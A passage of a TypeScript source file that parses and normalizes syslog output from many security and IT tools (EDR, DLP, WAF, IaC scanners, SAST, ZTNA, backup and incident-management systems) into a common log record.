    level: sevMap[String(severity ?? "").toLowerCase()] ?? "warn",
    category: "endpoint",
    message: `CrowdStrike OverWatch: ${activity ?? "threat"} threat=${threat ?? "?"} host=${hostname ?? "?"} tactic=${tactic ?? "?"} technique=${technique ?? "?"}`,
    hostname: hostname,
    rawLine: line,
    parserUsed: "parseCrowdStrikeOverWatch",
  };
}

// Trellix (McAfee) DLP syslog
//   McAfeeDLP: PolicyName=... RuleName=... Severity=... SourceUser=... DestinationHost=... Action=...
export function parseTrellixDLP(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:trellix|mcafee)\b/i.test(line)) return null;
  if (!/\b(?:DLP|data.loss|data.leak|PolicyName=|RuleName=)\b/i.test(line)) return null;
  const policy = _kvq(line, "PolicyName");
  const rule = _kvq(line, "RuleName");
  const severity = line.match(/\bSeverity=([^\s,;]+)/i)?.[1];
  const user = line.match(/\bSource(?:User|Name)=([^\s,;]+)/i)?.[1];
  const destHost = line.match(/\bDest(?:ination)?(?:Host|Addr)=([^\s,;]+)/i)?.[1];
  const action = line.match(/\bAction=([^\s,;]+)/i)?.[1];
  const fileType = _kvq(line, "FileType");
  if (!policy && !rule) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info",
  };
  return {
    timestamp: new Date(),
    source: "trellix-dlp",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "warn",
    category: "endpoint",
    message: `Trellix DLP: policy="${policy ?? "?"}" rule="${rule ?? "?"}" user=${user ?? "?"} dest=${destHost ?? "?"} action=${action ?? "?"}${fileType ? " type=" + fileType : ""}`,
    user: safeUser(user),
    destinationIp: safeIp(destHost),
    action: action,
    rawLine: line,
    parserUsed: "parseTrellixDLP",
  };
}

// Microsoft Defender for Endpoint (MDE) syslog streaming
//   MicrosoftDefenderATP: DeviceId=... AlertId=... Category=... Severity=... Title=... ProcessName=...
export function parseMSDefenderATPSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:Microsoft.Defender|MicrosoftDefender|DefenderATP|MDE)\b/i.test(line)) return null;
  const alertId = line.match(/\bAlertId=([^\s,;]+)/i)?.[1];
  const title = line.match(/\bTitle=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  const category = line.match(/\bCategory=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bSeverity=([^\s,;]+)/i)?.[1];
  const deviceId = line.match(/\bDeviceId=([^\s,;]+)/i)?.[1];
  const process = line.match(/\bProcessName=([^\s,;]+)/i)?.[1];
  const user = line.match(/\b(?:AccountName|UserName)=([^\s,;]+)/i)?.[1];
  if (!alertId && !title) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info",
  };
  return {
    timestamp: new Date(),
    source: "ms-defender-atp",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "warn",
    category: "endpoint",
    message: `Defender ATP: ${title ?? alertId ?? "alert"} severity=${severity ?? "?"} device=${deviceId ?? "?"} process=${process ?? "?"}`,
    user: safeUser(user),
    rawLine: line,
    parserUsed: "parseMSDefenderATPSyslog",
  };
}

// SentinelOne Deep Visibility syslog
//   SentinelOne DeepViz: event_type=... src_ip=... dst_ip=... process_name=... file_path=... sha256=...
export function parseSentinelOneDeepVizSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bsentinelone\b/i.test(line)) return null;
  if (!/\b(?:deep.viz|DeepVisibility|deep_visibility|telemetry)\b/i.test(line)) return null;
  const evtType = line.match(/\bevent(?:_type)?=([^\s,;]+)/i)?.[1];
  const srcIp = line.match(/\bsrc(?:_ip)?=([^\s,;]+)/i)?.[1];
  const dstIp = line.match(/\bdst(?:_ip)?=([^\s,;]+)/i)?.[1];
  const process = line.match(/\bprocess(?:_name)?=([^\s,;]+)/i)?.[1];
  const filePath = line.match(/\bfile(?:_path)?=([^\s,;]+)/i)?.[1];
  const sha256 = line.match(/\bsha256=([^\s,;]+)/i)?.[1];
  if (!evtType && !process) return null;
  return {
    timestamp: new Date(),
    source: "sentinelone-deep-visibility",
    level: "info",
    category: "endpoint",
    // A TRUNCATED HASH IS NOT A HASH — 16 characters and an ellipsis match no
    // IOC list and no rule, and indicators are extracted from the rendered
    // text, so the digest never became one. The `?` fillers went with it: they
    // read as stated unknowns for fields the record does not carry.
    message: [`SentinelOne Deep Visibility: ${evtType ?? "event"}`,
              process ? `process=${process}` : "",
              srcIp ? `src=${srcIp}` : "",
              dstIp ? `dst=${dstIp}` : "",
              sha256 ? `sha256=${sha256}` : ""].filter(Boolean).join(" "),
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    rawLine: line,
    parserUsed: "parseSentinelOneDeepVizSyslog",
  };
}

// ── Batch 40 — HIDS, Runtime Security, Cloud WAF, Compliance Scanning ─────────

// AIDE (Advanced Intrusion Detection Environment) syslog
//   AIDE: Entry /etc/passwd in database inode differs from filesystem
export function parseAIDE(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\baide\b/i.test(line)) return null;
  const changed = line.match(/Entry\s+([^\s]+)\s+in/i)?.[1];
  const diffType = line.match(/\b(inode|mtime|size|checksum|permissions|owner)\s+differs?\b/i)?.[1];
  const action = line.match(/\b(added|removed|changed|differs?)\b/i)?.[0];
  if (!changed && !diffType && !action) return null;
  return {
    timestamp: new Date(),
    source: "aide",
    level: "warn",
    category: "security",
    message: `AIDE: File integrity change — ${changed ?? "entry"} ${diffType ? diffType + " differs" : action ?? "modified"}`,
    rawLine: line,
    parserUsed: "parseAIDE",
  };
}

// Lynis security auditing syslog
//   Lynis: 2024-01-15 12:00:00 Result: found issue in test AUTH-9283 (Suggestion: ...)
export function parseLynis(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\blynis\b/i.test(line)) return null;
  const testId = line.match(/\b([A-Z]{2,6}-\d{4,6})\b/)?.[1];
  const result = line.match(/Result:\s*([^\(]+?)(?:\(|$)/i)?.[1]?.trim();
  const warning = line.match(/Warning:\s*(.+?)(?:;|$)/i)?.[1]?.trim();
  const suggestion = line.match(/Suggestion:\s*(.+?)(?:;|$)/i)?.[1]?.trim();
  if (!testId && !result && !warning) return null;
  const isWarning = /warning|issue|failed|critical/i.test(result ?? warning ?? "");
  return {
    timestamp: new Date(),
    source: "lynis",
    level: warning ? "warn" : isWarning ? "warn" : "info",
    category: "compliance",
    message: `Lynis ${testId ?? "audit"}: ${warning ?? result ?? suggestion ?? "finding"}`,
    rawLine: line,
    parserUsed: "parseLynis",
  };
}

// rkhunter (Rootkit Hunter) syslog
//   rkhunter: Warning: The file /usr/bin/passwd has been changed  or  rkhunter: Checking for rootkits... [ NONE FOUND ]
export function parseRkhunter(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\brkhunter\b/i.test(line)) return null;
  const warning = line.match(/Warning:\s*(.+?)(?:$)/i)?.[1]?.trim();
  const check = line.match(/Checking\s+(.+?)\.\.\./i)?.[1]?.trim();
  const result = line.match(/\[\s*(WARNING|FOUND|NOT FOUND|NONE FOUND|OK|INFECTED)\s*\]/i)?.[1];
  if (!warning && !check && !result) return null;
  const isAlert = /warning|found|infected/i.test(result ?? warning ?? "");
  return {
    timestamp: new Date(),
    source: "rkhunter",
    level: /infected|warning/i.test(result ?? warning ?? "") ? "error" : isAlert ? "warn" : "info",
    category: "security",
    message: `rkhunter: ${warning ?? (check ? "Checking " + check + " [" + (result ?? "?") + "]" : result ?? "scan event")}`,
    rawLine: line,
    parserUsed: "parseRkhunter",
  };
}

// Signal Sciences / Fastly NGWAF syslog
//   sigsci: type=BLOCK from=1.2.3.4 to=https://example.com/api tags=SQLI,XSS useragent="Mozilla/..."
export function parseSignalSciencesSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:sigsci|signal.sciences|ngwaf)\b/i.test(line)) return null;
  const type = line.match(/\btype=([^\s,;]+)/i)?.[1];
  const from = line.match(/\bfrom=([^\s,;]+)/i)?.[1];
  const to = line.match(/\bto=([^\s,;]+)/i)?.[1];
  const tags = line.match(/\btags=([^\s,;]+)/i)?.[1];
  if (!type && !from) return null;
  return {
    timestamp: new Date(),
    source: "signal-sciences",
    level: type === "BLOCK" ? "warn" : "info",
    category: "network",
    message: `Signal Sciences: ${type ?? "event"} from=${from ?? "?"} to=${to ?? "?"} tags=${tags ?? "none"}`,
    sourceIp: safeIp(from),
    action: type?.toLowerCase(),
    rawLine: line,
    parserUsed: "parseSignalSciencesSyslog",
  };
}

// ── Batch 41 — ZTNA, IaC Security, Container Supply Chain, Kubernetes Policy ──

// Twingate ZTNA syslog
//   twingate: event_type=access_attempt user=... resource=... result=allowed|denied connector=...
export function parseTwingateSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\btwingate\b/i.test(line)) return null;
  const evtType = line.match(/\bevent(?:_type)?=([^\s,;]+)/i)?.[1];
  const user = line.match(/\buser=([^\s,;]+)/i)?.[1];
  const resource = _kvq(line, "resource");
  const result = line.match(/\bresult=([^\s,;]+)/i)?.[1];
  const connector = line.match(/\bconnector=([^\s,;]+)/i)?.[1];
  if (!evtType && !user && !resource) return null;
  return {
    timestamp: new Date(),
    source: "twingate",
    level: result === "denied" ? "warn" : "info",
    category: "network",
    message: `Twingate: ${evtType ?? "access"} user=${user ?? "?"} resource=${resource ?? "?"} result=${result ?? "?"}${connector ? " connector=" + connector : ""}`,
    user: safeUser(user),
    action: result,
    rawLine: line,
    parserUsed: "parseTwingateSyslog",
  };
}

// Tailscale network access syslog
//   tailscale: nodeKey=... action=accept|drop srcIP=... dstIP=... proto=...
export function parseTailscaleSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\btailscale\b/i.test(line)) return null;
  const nodeKey = line.match(/\bnodeKey=([^\s,;]+)/i)?.[1];
  const action = line.match(/\baction=([^\s,;]+)/i)?.[1];
  const srcIp = line.match(/\bsrcIP=([^\s,;]+)/i)?.[1] ?? line.match(/\bsrc(?:_ip)?=([^\s,;]+)/i)?.[1];
  const dstIp = line.match(/\bdstIP=([^\s,;]+)/i)?.[1] ?? line.match(/\bdst(?:_ip)?=([^\s,;]+)/i)?.[1];
  const proto = line.match(/\bproto=([^\s,;]+)/i)?.[1];
  if (!nodeKey && !srcIp && !action) return null;
  return {
    timestamp: new Date(),
    source: "tailscale",
    level: action === "drop" ? "warn" : "info",
    category: "network",
    message: `Tailscale: ${action ?? "event"} src=${srcIp ?? "?"} dst=${dstIp ?? "?"} proto=${proto ?? "?"}${nodeKey ? " node=" + nodeKey : ""}`,
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    action: action,
    rawLine: line,
    parserUsed: "parseTailscaleSyslog",
  };
}

// tfsec / Trivy IaC configuration scan syslog
//   tfsec: CRITICAL [aws-s3-block-public-acls] S3 bucket has public access block disabled — main.tf line 10
export function parseTfsecSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:tfsec|trivy.*config)\b/i.test(line)) return null;
  const severity = line.match(/\b(CRITICAL|HIGH|MEDIUM|LOW|INFO)\b/)?.[1];
  const ruleId = line.match(/\[([a-z0-9-]+\/[a-z0-9-]+)\]/i)?.[1];
  const desc = line.match(/\]\s+(.+?)(?:\s+—|\s+-{2}|$)/i)?.[1]?.trim();
  const file = line.match(/\b([a-z0-9_-]+\.(?:tf|yaml|yml|json))\b/i)?.[1];
  const lineNo = line.match(/line\s+(\d+)/i)?.[1];
  if (!severity && !ruleId) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    CRITICAL: "error", HIGH: "error", MEDIUM: "warn", LOW: "info", INFORMATIONAL: "info", INFO: "info",
  };
  return {
    timestamp: new Date(),
    source: "tfsec",
    level: sevMap[severity ?? "MEDIUM"] ?? "warn",
    category: "vulnerability",
    message: `tfsec: [${ruleId ?? severity}] ${desc ?? "IaC issue"} in ${file ?? "?"}:${lineNo ?? "?"}`,
    rawLine: line,
    parserUsed: "parseTfsecSyslog",
  };
}

// KICS (Keeping Infrastructure as Code Secure) syslog
//   kics: [HIGH] AWS S3 Bucket Not Encrypted — terraform/main.tf:15 (query_id=...)
export function parseKICSSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bkics\b/i.test(line)) return null;
  const severity = line.match(/\[(CRITICAL|HIGH|MEDIUM|LOW|INFO|TRACE)\]/i)?.[1];
  const desc = line.match(/\]\s+(.+?)(?:\s+—|\s+-{2}|$)/i)?.[1]?.trim();
  const file = line.match(/([a-z0-9/_.-]+\.(?:tf|yaml|yml|json|hcl)):(\d+)/i)?.[1];
  const lineNo = line.match(/([a-z0-9/_.-]+\.(?:tf|yaml|yml|json|hcl)):(\d+)/i)?.[2];
  const queryId = line.match(/query_id=([^\s,;]+)/i)?.[1];
  if (!severity && !desc && !queryId) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    CRITICAL: "error", HIGH: "error", MEDIUM: "warn", LOW: "info", INFORMATIONAL: "info", INFO: "info", TRACE: "info",
  };
  return {
    timestamp: new Date(),
    source: "kics",
    level: sevMap[severity?.toUpperCase() ?? "MEDIUM"] ?? "warn",
    category: "vulnerability",
    message: `KICS: [${severity}] ${desc ?? "IaC finding"} ${file ? "in " + file + ":" + lineNo : ""}${queryId ? " (id=" + queryId + ")" : ""}`,
    rawLine: line,
    parserUsed: "parseKICSSyslog",
  };
}

// Anchore Enterprise / Grype container security syslog
//   anchore: image=... vulnerability=CVE-2023-1234 package=openssl severity=HIGH fix=1.2.3
export function parseAnchoreSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\banchore\b/i.test(line)) return null;
  const image = line.match(/\bimage=([^\s,;]+)/i)?.[1];
  const vuln = line.match(/\bvulnerability=([^\s,;]+)/i)?.[1];
  const pkg = line.match(/\bpackage=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const fix = line.match(/\bfix=([^\s,;]+)/i)?.[1];
  if (!image && !vuln) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info", negligible: "info",
  };
  return {
    timestamp: new Date(),
    source: "anchore",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "warn",
    category: "vulnerability",
    message: `Anchore: ${vuln ?? "finding"} in ${pkg ?? "?"} (image=${image ?? "?"}) severity=${severity ?? "?"}${fix ? " fix=" + fix : ""}`,
    rawLine: line,
    parserUsed: "parseAnchoreSyslog",
  };
}

// ── Batch 39 — DAST/Secrets Scanners, Backup Platforms, Network DDoS ─────────

// Invicti (formerly Netsparker) DAST scanner syslog
//   invicti: vulnerability_type=... severity=... url=... cvss_score=...
export function parseInvictiNetsparker(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:invicti|netsparker)\b/i.test(line)) return null;
  const vulnType = line.match(/\bvulnerability_type=([^,;]+?)(?:,|;|$)/i)?.[1]?.trim();
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const url = _kvq(line, "url");
  const cvss = line.match(/\bcvss(?:_score)?=([^\s,;]+)/i)?.[1];
  if (!vulnType && !url) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info",
  };
  return {
    timestamp: new Date(),
    source: "invicti",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "warn",
    category: "vulnerability",
    message: `Invicti: ${vulnType ?? "finding"} at ${url ?? "unknown"} (CVSS: ${cvss ?? "N/A"})`,
    rawLine: line,
    parserUsed: "parseInvictiNetsparker",
  };
}

// Nuclei vulnerability scanner syslog
//   nuclei: [template-id] [type] [severity] matched [url] [host]
export function parseNucleiSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bnuclei\b/i.test(line)) return null;
  const templateId = line.match(/\[([a-z0-9_-]+(?::[a-z0-9_-]+)?)\]/i)?.[1];
  const severity = line.match(/\b(?:critical|high|medium|low|info|unknown)\b/i)?.[0];
  const matched = line.match(/matched[:\s]+([^\s]+)/i)?.[1];
  const host = line.match(/\bhost=([^\s,;]+)/i)?.[1] ?? line.match(/\bat\s+([^\s]+)/i)?.[1];
  if (!templateId && !matched) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info", info: "info", unknown: "info",
  };
  return {
    timestamp: new Date(),
    source: "nuclei",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "warn",
    category: "vulnerability",
    message: `Nuclei: ${templateId ?? "template"} matched ${matched ?? host ?? "target"}`,
    hostname: host,
    rawLine: line,
    parserUsed: "parseNucleiSyslog",
  };
}

// Bandit Python SAST syslog
//   bandit: test_id=B105 severity=HIGH confidence=MEDIUM filename=... line_number=... issue_text=...
export function parseBanditSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bbandit\b/i.test(line)) return null;
  const testId = line.match(/\btest_id=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const filename = line.match(/\bfilename=([^\s,;]+)/i)?.[1];
  const lineNo = line.match(/\bline_number=([^\s,;]+)/i)?.[1];
  const issue = line.match(/\bissue_text=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  if (!testId && !issue) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info",
  };
  return {
    timestamp: new Date(),
    source: "bandit",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "warn",
    category: "vulnerability",
    message: `Bandit ${testId ?? ""}: ${issue ?? "finding"} in ${filename ?? "unknown"}:${lineNo ?? "?"}`,
    rawLine: line,
    parserUsed: "parseBanditSyslog",
  };
}

// TruffleHog secrets scanner syslog
//   trufflehog: detector=... verified=true|false source_metadata=... raw_v2=...
export function parseTruffleHogSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\btrufflehog\b/i.test(line)) return null;
  const detector = line.match(/\bdetector(?:_name)?=([^\s,;]+)/i)?.[1];
  const verified = line.match(/\bverified=([^\s,;]+)/i)?.[1];
  const branch = line.match(/\bbranch=([^\s,;]+)/i)?.[1];
  const repo = line.match(/\brepo(?:sitory)?=([^\s,;]+)/i)?.[1];
  if (!detector) return null;
  return {
    timestamp: new Date(),
    source: "trufflehog",
    level: verified?.toLowerCase() === "true" ? "error" : "warn",
    category: "vulnerability",
    message: `TruffleHog: ${detector} secret found${verified === "true" ? " (verified)" : ""} in ${repo ?? "repo"}${branch ? " branch=" + branch : ""}`,
    rawLine: line,
    parserUsed: "parseTruffleHogSyslog",
  };
}

// NetScout / Arbor DDoS protection syslog
//   netscout: alert_id=... type=... source_ip=... dest_ip=... bandwidth=... pps=... action=...
export function parseNetScoutArbor(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:netscout|arbor(?:networks)?|sightline|peakflow)\b/i.test(line)) return null;
  const alertId = line.match(/\balert(?:_id)?=([^\s,;]+)/i)?.[1];
  const type = line.match(/\btype=([^\s,;]+)/i)?.[1];
  const srcIp = line.match(/\bsource_ip=([^\s,;]+)/i)?.[1] ?? line.match(/\bsrc(?:_ip)?=([^\s,;]+)/i)?.[1];
  const destIp = line.match(/\bdest(?:ination)?_ip=([^\s,;]+)/i)?.[1];
  const bw = line.match(/\bbandwidth=([^\s,;]+)/i)?.[1];
  const action = line.match(/\baction=([^\s,;]+)/i)?.[1];
  if (!alertId && !type) return null;
  return {
    timestamp: new Date(),
    source: "netscout-arbor",
    level: "warn",
    category: "network",
    message: `NetScout: ${type ?? "alert"} ${alertId ?? ""} src=${srcIp ?? "?"} dst=${destIp ?? "?"} bw=${bw ?? "?"}`,
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(destIp),
    action: action,
    rawLine: line,
    parserUsed: "parseNetScoutArbor",
  };
}

// Acronis Cyber Protect / Backup syslog
//   acronis: event_type=... task_type=... status=... machine_name=... plan_name=...
export function parseAcronisSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bacronis\b/i.test(line)) return null;
  const eventType = line.match(/\bevent(?:_type)?=([^\s,;]+)/i)?.[1];
  const taskType = line.match(/\btask(?:_type)?=([^\s,;]+)/i)?.[1];
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  const machine = line.match(/\bmachine(?:_name)?=([^\s,;]+)/i)?.[1];
  const plan = line.match(/\bplan(?:_name)?=([^\s,;]+)/i)?.[1];
  if (!eventType && !status) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    error: "error", failed: "error", warning: "warn", succeeded: "info", success: "info", info: "info",
  };
  return {
    timestamp: new Date(),
    source: "acronis",
    level: sevMap[String(status ?? "").toLowerCase()] ?? "info",
    category: "system",
    message: `Acronis: ${taskType ?? eventType ?? "event"} status=${status ?? "?"} machine=${machine ?? "?"} plan=${plan ?? "?"}`,
    hostname: machine,
    rawLine: line,
    parserUsed: "parseAcronisSyslog",
  };
}

// Datto RMM / BCDR syslog
//   datto: alert_type=... device_name=... site_name=... severity=... description=...
export function parseDattoSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bdatto\b/i.test(line)) return null;
  const alertType = line.match(/\balert(?:_type)?=([^\s,;]+)/i)?.[1];
  const device = line.match(/\bdevice(?:_name)?=([^\s,;]+)/i)?.[1];
  const site = line.match(/\bsite(?:_name)?=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const desc = line.match(/\bdescription=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  if (!alertType && !device) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info", info: "info",
  };
  return {
    timestamp: new Date(),
    source: "datto",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "warn",
    category: "system",
    message: `Datto: ${alertType ?? "alert"} device=${device ?? "?"} site=${site ?? "?"}${desc ? " — " + desc : ""}`,
    hostname: device,
    rawLine: line,
    parserUsed: "parseDattoSyslog",
  };
}

// ── Batch 37 — Incident Mgmt, AIOps, Network Traffic, More SAST ──────────────

// OpsGenie alert syslog
//   opsgenie: alert_id=... alias=... priority=... status=... message=...
export function parseOpsGenieSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bopsgenie\b/i.test(line)) return null;
  const alertId = line.match(/\balert_id=([^\s,;]+)/i)?.[1];
  const priority = line.match(/\bpriority=([^\s,;]+)/i)?.[1];
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  const message = line.match(/\bmessage=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  const sourceField = line.match(/\bsource=([^\s,;]+)/i)?.[1];
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    P1: "error", P2: "error", P3: "warn", P4: "info", P5: "info",
  };
  return {
    timestamp: new Date(),
    source: "opsgenie",
    // A numeric priority throws TypeError here and discards the record.
    level: sevMap[String(priority ?? "").toUpperCase()] ?? "info",
    category: "incident_management",
    message: `OpsGenie: [${priority ?? "?"}] ${message ?? alertId ?? "alert"} — ${status ?? "new"}${sourceField ? ` (from ${sourceField})` : ""}`,
    rawLine: line,
    parserUsed: "opsgenie-syslog",
  };
}

// ntopng network traffic analysis syslog
//   ntopng: alert_type=... severity=... src_ip=... dst_ip=... proto=... info=...
export function parseNtopngSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bntopng\b/i.test(line)) return null;
  const alertType = line.match(/\balert_type=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const srcIp = line.match(/\bsrc_ip=([^\s,;]+)/i)?.[1] ?? extractIPs(line)[0];
  const dstIp = line.match(/\bdst_ip=([^\s,;]+)/i)?.[1] ?? extractIPs(line)[1];
  const proto = line.match(/\bproto=([^\s,;]+)/i)?.[1];
  const info = line.match(/\binfo=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    error: "error", warning: "warn", info: "info", notice: "info",
  };
  return {
    timestamp: new Date(),
    source: "ntopng",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "info",
    category: "network_security",
    message: `ntopng: ${alertType ?? "traffic alert"}${srcIp ? ` from ${srcIp}` : ""}${dstIp ? ` to ${dstIp}` : ""}${proto ? ` [${proto}]` : ""}${info ? ` — ${info}` : ""}`,
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    protocol: safeProto(proto),
    rawLine: line,
    parserUsed: "ntopng-syslog",
  };
}

// Semgrep SAST syslog
//   semgrep: rule_id=... severity=... file=... line=... message=...
export function parseSemgrepSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bsemgrep\b/i.test(line)) return null;
  const ruleId = line.match(/\brule_id=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const file = _kvq(line, "file");
  const message = line.match(/\bmessage=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    error: "error", warning: "warn", info: "info",
  };
  return {
    timestamp: new Date(),
    source: "semgrep",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "info",
    category: "application_security",
    message: `Semgrep: [${severity ?? "?"}] ${ruleId ?? "finding"}${file ? ` in ${file}` : ""}${message ? ` — ${message}` : ""}`,
    rawLine: line,
    parserUsed: "semgrep-syslog",
  };
}

// GitLab security scan syslog
//   gitlab: scan_type=... severity=... vulnerability=... project=... branch=...
export function parseGitLabSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bgitlab\b/i.test(line)) return null;
  const scanType = line.match(/\bscan_type=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const vulnerability = line.match(/\bvulnerability=([^,;]+?)(?:,|;|$)/i)?.[1]?.trim();
  const project = line.match(/\bproject=([^\s,;]+)/i)?.[1];
  const user = line.match(/\buser=([^\s,;]+)/i)?.[1];
  const event = line.match(/\bevent=([^\s,;]+)/i)?.[1];
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info", info: "info",
  };

  // THIS PARSER USED TO CALL EVERY GITLAB LINE A SECURITY FINDING. Its gate is
  // the vendor name alone, and GitLab writes far more than scan results down the
  // same pipe — audit events above all. With no scan_type, no severity and no
  // vulnerability, `project_export_started project=corp/payroll user=jdoe` was
  // composed as:
  //
  //   GitLab security: [?] finding in corp/payroll
  //
  // The export — the whole event, and the thing a rule about code leaving the
  // company has to read — was gone, replaced by a finding that does not exist and
  // a severity of `?`. Measured: no rule in the library could see the export, and
  // an analyst opening the alert would have been told about a vulnerability.
  //
  // So the scan composition now requires SCAN EVIDENCE, and anything else is
  // composed as the audit event it is, keeping the verb the record leads with.
  const scanish = scanType != null || severity != null || vulnerability != null;
  if (!scanish) {
    // `project_export_started`, `repository_download`, `user_created` — GitLab's
    // audit events lead with a snake_case verb, either as `event=` or as the first
    // token after the program name.
    const audit = event ?? line.match(/\bgitlab[^\n]{0,12}?[:\]]\s*([a-z][a-z0-9]*(?:_[a-z0-9]+){1,4})\b/i)?.[1];
    if (audit) {
      const ip = line.match(/\bip=([0-9a-f.:]+)/i)?.[1];
      return {
        timestamp: new Date(),
        source: "gitlab",
        level: "info",
        category: "audit",
        message: `GitLab ${audit}${project ? ` project=${project}` : ""}${user ? ` user=${user}` : ""}${ip ? ` ip=${ip}` : ""}`,
        user: safeUser(user),
        sourceIp: ip,
        rawLine: line,
        parserUsed: "gitlab-syslog",
      };
    }
  }

  return {
    timestamp: new Date(),
    source: "gitlab",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "info",
    category: "application_security",
    message: `GitLab ${scanType ?? event ?? "security"}: [${severity ?? "?"}] ${vulnerability ?? "finding"}${project ? ` in ${project}` : ""}`,
    user: safeUser(user),
    rawLine: line,
    parserUsed: "gitlab-syslog",
  };
}

// xMatters flow designer syslog
//   xmatters: event_id=... event_type=... priority=... status=... recipient=...
export function parseXMatters(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bxmatters\b/i.test(line)) return null;
  const eventId = line.match(/\bevent_id=([^\s,;]+)/i)?.[1];
  const eventType = line.match(/\bevent_type=([^\s,;]+)/i)?.[1];
  const priority = line.match(/\bpriority=([^\s,;]+)/i)?.[1];
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  const recipient = line.match(/\brecipient=([^\s,;]+)/i)?.[1];
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    CRITICAL: "error", HIGH: "error", MEDIUM: "warn", LOW: "info", INFORMATIONAL: "info",
  };
  return {
    timestamp: new Date(),
    source: "xmatters",
    // A numeric priority throws TypeError here and discards the record.
    level: sevMap[String(priority ?? "").toUpperCase()] ?? "info",
    category: "incident_management",
    message: `xMatters: ${eventType ?? "event"} [${priority ?? "?"}] — ${status ?? "created"}${recipient ? ` → ${recipient}` : ""}${eventId ? ` (${eventId})` : ""}`,
    user: safeUser(recipient),
    rawLine: line,
    parserUsed: "xmatters",
  };
}

// ── Batch 35 — CSPM/IaC, MDM, AV, Secrets Management, Vulnerability Mgmt ──────

